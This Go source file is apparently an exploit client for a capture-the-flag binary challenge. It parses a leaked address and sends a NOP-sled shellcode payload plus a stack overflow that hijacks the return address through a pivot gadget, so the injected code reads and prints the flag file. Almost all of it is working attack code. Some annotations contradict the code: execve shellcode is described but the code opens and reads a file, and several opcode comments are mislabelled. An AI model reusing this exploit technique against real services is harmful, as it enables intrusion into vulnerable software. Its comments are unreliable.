// Command aegge exploits the Nordpolens æggejagt service.
//
// main() mmaps one RWX page ("nisselandskab"), prints its base, fills it with the
// pattern 7*i+19, then reads 192 bytes of our gift at a random offset in
// [256, 3904] of that page. collect_note() then does read(0, buf, 0x48) into an
// 8-byte stack buffer, so we overwrite the saved rbp and the return address, and
// pivot_gadget (push rbp; mov rbp,rsp; jmp *%rsp) executes the bytes it just
// pushed at buf+16: the saved-rbp value itself.
//
// The saved rbp is therefore the start of the shellcode. It begins
// "movabs rax, <base+offset>; jmp rax", which spans the saved-rbp slot and the
// first two bytes of the return-address slot, so the immediate is split across
// the two slots. The offset inside the page is random, so the gift is a NOP sled
// with the execve shellcode at the front and the "/bin/sh" string at the end;
// a run wins when the jump lands inside the sled.
//
// Usage: aegge [--tls] [-tries 40] <host> <port>
package main

import (
	"bufio"
	"crypto/tls"
	"flag"
	"fmt"
	"math/rand"
	"net"
	"os"
	"os/exec"
	"regexp"
	"strconv"
	"strings"
	"time"
)

const (
	pivot      = 0x4011f6 // push rbp; mov rbp,rsp; jmp *%rsp
	pageSize   = 0x1000
	minOff     = 256
	spanOff    = 3649 // the gift lands at 256 + random % 3649
	giftLen    = 192
	noteLen    = 72
	flagBytes  = 64    // bytes of the flag file the payload writes out
	sledLen    = 96    // NOPs at the front of the gift; a jump must land in here
	defaultOff = 0x800 // landing point used by -payload
)

// gift is the 192 bytes main reads into the RWX page at a random offset, and
// the whole payload: the seccomp filter in julefred allows read, write, open,
// openat, close and exit and fakes execve as a no-op, so the payload opens the
// flag file itself instead of starting a shell.
//
// Layout: NOP sled, then code, then the flag path. The read reuses the path
// bytes as its buffer, which is what keeps this inside 192 bytes. A try wins
// when the jump from the note lands in the sled, so the slide runs into the
// code before hitting the page's own pattern bytes.
// gift is the 192 bytes main reads into the RWX page at a random offset, and
// the whole payload: the seccomp filter in julefred allows read, write, open,
// openat, close and exit and fakes execve as a no-op, so the payload opens the
// flag file itself instead of starting a shell.
//
// Layout: NOP sled, then code, then the flag path, which the read reuses as its
// buffer - that is what keeps this inside 192 bytes. The code first writes the
// first eight path bytes to stdout, so a try that landed in the sled is visible
// even when the flag read goes wrong, then writes the flag and exits.
//
// The registers are not clean on entry: the note chain left eax and edi at 0
// from close(0), which the code uses (inc edi rather than mov edi, 1, and cdq to
// clear the upper half of edx).
func gift(path string) []byte {
	c := []byte{
		0x48, 0x31, 0xf6, // 00 xor esi, esi (O_RDONLY)
		0x48, 0x8d, 0x3d, 0, 0, 0, 0, // 03 lea rdi, [rip+disp] -> path
		0xb0, 0x02, // 09 mov al, 2 (open)
		0x0f, 0x05, // 10 syscall: eax = fd
		0x89, 0xc3, // 12 mov ebx, eax (keep the fd)
		0x0f, 0xca, // 14 cdq: edx = 0, because eax = fd is positive
		0x48, 0x31, 0xff, // 16 xor edi, edi
		0xff, 0xc7, // 19 inc edi (edi = 1, stdout)
		0x48, 0x8d, 0x35, 0, 0, 0, 0, // 21 lea rsi, [rip+disp] -> path again
		0xb2, 0x08, // 28 mov dl, 8
		0xb0, 0x01, // 30 mov al, 1 (write)
		0x0f, 0x05, // 31 syscall: write(1, path, 8) - the landing marker
		0x89, 0xdf, // 33 mov edi, ebx (fd)
		0x31, 0xc0, // 35 xor eax, eax (read)
		0xb2, flagBytes, // 37 mov dl, flagBytes (rsi still points at the path)
		0x0f, 0x05, // 39 syscall: eax = n
		0x89, 0xc2, // 41 mov edx, eax
		0x48, 0x31, 0xff, // 43 xor edi, edi
		0xff, 0xc7, // 46 inc edi (stdout)
		0xb0, 0x01, // 48 mov al, 1 (write)
		0x0f, 0x05, // 49 syscall: write(1, buffer, n) - the flag
		0xb0, 0x3c, // 51 mov al, 60 (exit)
		0x0f, 0x05, // 53 syscall: exit(1) after the two writes, so the
		// connection closes at once instead of waiting out the deadline
	}
	pathAt := len(c)
	c = append(c, []byte(path)...)
	c = append(c, 0)
	g := make([]byte, giftLen)
	for i := range g {
		g[i] = 0x90
	}
	if sledLen+len(c) > giftLen {
		panic("gift payload does not fit in the page")
	}
	copy(g[sledLen:], c)
	// Both leas reach the path that follows the code; the displacement counts
	// from the instruction after the lea, which is why the two differ.
	put32(g[sledLen+6:], uint32(pathAt-10))
	put32(g[sledLen+26:], uint32(pathAt-30))
	return g
}

// note is the 72 bytes for collect_note, and stage 1: the note buffer is on the
// stack, which is RWE (GNU_STACK), so it runs directly.
//
// collect_note does read(0, rbp-8, 0x48); close(0); leave; ret, so leave pops
// the qword at n[8:16] into rbp and ret pops n[16:24] as the return address,
// which is pivot_gadget. The gadget's push rbp stores the n[8:16] value at
// note+16 and jmp *%rsp starts executing there, so those eight bytes are the
// first instruction: the start of "movabs rax, target". Its last two bytes and
// the jmp rax that follows live at note+24, past the return-address slot.
//
// target is base+X for a fixed X, and wins when the gift happens to have landed
// so that X falls inside the sled.
func note(target uint64) []byte {
	n := make([]byte, noteLen)
	for i := range n {
		n[i] = 0x90
	}
	n[8] = 0x48 // movabs rax, imm64: the immediate continues past the pivot
	n[9] = 0xb9
	copy(n[10:], le64(target)[:6])
	put64(n[16:], pivot)
	copy(n[24:], le64(target)[6:])
	n[26] = 0xff // jmp rax
	n[27] = 0xe0
	return n
}

// sweepOff returns landing points that cover the whole page, not just the
// expected random range, so a full sweep wins once even if the offset model is
// a little off. One point falls inside the 96-byte sled for any gift offset.
func sweepOff() []uint64 {
	var offs []uint64
	for off := uint64(0); off+minOff < pageSize; off += sledLen {
		offs = append(offs, off+minOff)
	}
	return offs
}

// pickJump chooses the landing point inside the page. The gift lands at a
// random offset and only its first sledLen bytes are NOPs, so a fresh guess per
// try wins roughly one connection in forty.
func pickJump(fixed uint64) uint64 {
	if fixed != 0 {
		return fixed
	}
	return minOff + uint64(rand.Intn(int(spanOff)))
}

func main() {
	var (
		useTLS  = flag.Bool("tls", false, "wrap the connection in TLS")
		tries   = flag.Int("tries", 60, "connections to attempt")
		jump    = flag.Uint64("jump", 0, "page offset to jump at (0 = guess a new one per try)")
		prog    = flag.String("exec", "", "run this binary locally instead of connecting")
		path    = flag.String("path", flagPath, "flag file the payload opens")
		debug   = flag.Bool("debug", false, "print what a missed try answered")
		sweep   = flag.Bool("sweep", false, "step the landing point over the whole random-offset range instead of guessing")
		payload = flag.Bool("payload", false, "print the gift, a note and stage 2, then exit")
	)
	flag.Parse()
	verbose = *debug
	if *payload {
		all := append([]byte{}, gift(*path)...)
		all = append(all, note(*baseFlag+defaultOff)...)
		os.Stdout.Write(all)
		return
	}
	args := flag.Args()
	if *prog != "" {
		for i := 1; i <= *tries; i++ {
			off := pickJump(*jump)
			out, ok, err := runLocal(*prog, *path, off)
			if err != nil {
				fmt.Fprintln(os.Stderr, "local:", err)
				os.Exit(1)
			}
			if ok {
				fmt.Printf("local try %d jump=0x%x\n%s\n", i, off, out)
				return
			}
			fmt.Fprintf(os.Stderr, "local try %d jump=0x%x missed\n", i, off)
		}
		fmt.Fprintln(os.Stderr, "local: no flag")
		os.Exit(1)
	}
	if len(args) < 2 {
		fmt.Fprintln(os.Stderr, "usage: aegge [--tls] [-tries 40] [-jump off] <host> <port> | -exec <binary> [-path file]")
		os.Exit(1)
	}
	host, port := args[0], args[1]
	var offs []uint64
	if *sweep {
		offs = sweepOff()
	}
	for i := 1; i <= *tries; i++ {
		var off uint64
		if *sweep {
			off = offs[(i-1)%len(offs)]
		} else {
			off = pickJump(*jump)
		}
		out, ok := attempt(host, port, *path, off, *useTLS)
		if ok {
			fmt.Printf("try %d jump=0x%x\n%s\n", i, off, out)
			return
		}
		fmt.Fprintf(os.Stderr, "try %d jump=0x%x missed\n", i, off)
	}
	os.Exit(1)
}

// flagPath is the flag file inside the challenge container, and base is the
// mmap-ed page address -p base lets a debugger probe reuse one payload.
const flagPath = "/opt/julemanden/hemmelige-gaver/nordpol/flag.txt"

var baseFlag = flag.Uint64("base", 0x7ffff7f58000, "page address used by -payload")

// runLocal serves the exploit against a locally spawned copy of the binary, for
// checking the payload without an instance.
func runLocal(prog, flagFile string, jumpOff uint64) (string, bool, error) {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		return "", false, err
	}
	defer ln.Close()
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go func(c net.Conn) {
				defer c.Close()
				cmd := exec.Command(prog)
				cmd.Stdin = c
				cmd.Stdout = c
				cmd.Stderr = os.Stderr
				_ = cmd.Run()
			}(c)
		}
	}()
	_, portStr, _ := net.SplitHostPort(ln.Addr().String())
	out, ok := attempt("127.0.0.1", portStr, flagFile, jumpOff, false)
	return out, ok, nil
}

func attempt(host, port, flagFile string, jumpOff uint64, useTLS bool) (string, bool) {
	conn, err := dial(host, port, useTLS)
	if err != nil {
		fmt.Fprintln(os.Stderr, "dial:", err)
		return "", false
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(6 * time.Second))

	r := bufio.NewReader(conn)
	base, err := readBase(r)
	if err != nil {
		fmt.Fprintln(os.Stderr, "leak:", err)
		return "", false
	}

	giftBuf := gift(flagFile)
	if _, err := conn.Write(giftBuf); err != nil {
		fmt.Fprintln(os.Stderr, "write gift:", err)
		return "", false
	}
	// Wait for the note prompt before writing the note. That proves main's
	// read(0, base+off, 192) has taken the whole gift, so collect_note's
	// read(0, buf, 0x48) starts exactly at the note and the saved rbp and
	// return address are not shifted by a TCP split.
	if err := readUntil(r, "Skriv en lille hilsen"); err != nil && verbose {
		fmt.Fprintln(os.Stderr, "    note prompt:", err)
	}
	if _, err := conn.Write(note(base + jumpOff)); err != nil {
		fmt.Fprintln(os.Stderr, "write note:", err)
		return "", false
	}

	// Read until the connection goes quiet instead of waiting out the full
	// deadline: stage 2 writes the flag and exits, a missed try dies on the
	// pattern slide right away.
	var out []byte
	part := make([]byte, 4096)
	for {
		_ = conn.SetReadDeadline(time.Now().Add(900 * time.Millisecond))
		n, err := r.Read(part)
		out = append(out, part[:n]...)
		if err != nil || n == 0 {
			break
		}
	}
	s := string(out)
	i := strings.Index(s, "NC3{")
	if i < 0 {
		if verbose {
			tail := s
			if len(tail) > 120 {
				tail = tail[len(tail)-120:]
			}
			fmt.Fprintf(os.Stderr, "    replied %q\n", tail)
		}
		return "", false
	}
	j := strings.Index(s[i:], "}")
	if j < 0 {
		return "", false
	}
	return s[i : i+j+1], true
}

// readUntil drains r until want appears, which marks the boundary between two
// prompts and therefore between the program's two reads.
func readUntil(r *bufio.Reader, want string) error {
	part := make([]byte, 512)
	var seen []byte
	for {
		n, err := r.Read(part)
		seen = append(seen, part[:n]...)
		if strings.Contains(string(seen), want) {
			return nil
		}
		if err != nil {
			return err
		}
	}
}

// verbose makes a missed try report the last bytes it read back, which tells a
// crashed pattern slide apart from a shell that produced no output.
var verbose bool

var baseRe = regexp.MustCompile(`0x[0-9a-fA-F]{1,16}`)

// readBase consumes the banner and the "Nisselandskabet starter her: %p" leak.
func readBase(r *bufio.Reader) (uint64, error) {
	for i := 0; i < 12; i++ {
		line, err := r.ReadString('\n')
		if err != nil && line == "" {
			return 0, err
		}
		if !strings.Contains(line, "starter her") {
			continue
		}
		m := baseRe.FindString(line)
		if m == "" {
			return 0, fmt.Errorf("no pointer in %q", strings.TrimSpace(line))
		}
		v, err := strconv.ParseUint(m[2:], 16, 64)
		if err != nil {
			return 0, err
		}
		return v, nil
	}
	return 0, fmt.Errorf("leak line not found")
}

func dial(host, port string, useTLS bool) (net.Conn, error) {
	addr := host + ":" + port
	if useTLS {
		return tls.Dial("tcp", addr, &tls.Config{InsecureSkipVerify: true})
	}
	return net.Dial("tcp", addr)
}

func le64(v uint64) []byte {
	b := make([]byte, 8)
	for i := range b {
		b[i] = byte(v >> (8 * i))
	}
	return b
}

func put64(b []byte, v uint64) {
	copy(b, le64(v))
}

// put32 writes v little-endian into the first four bytes of b.
func put32(b []byte, v uint32) {
	b[0] = byte(v)
	b[1] = byte(v >> 8)
	b[2] = byte(v >> 16)
	b[3] = byte(v >> 24)
}
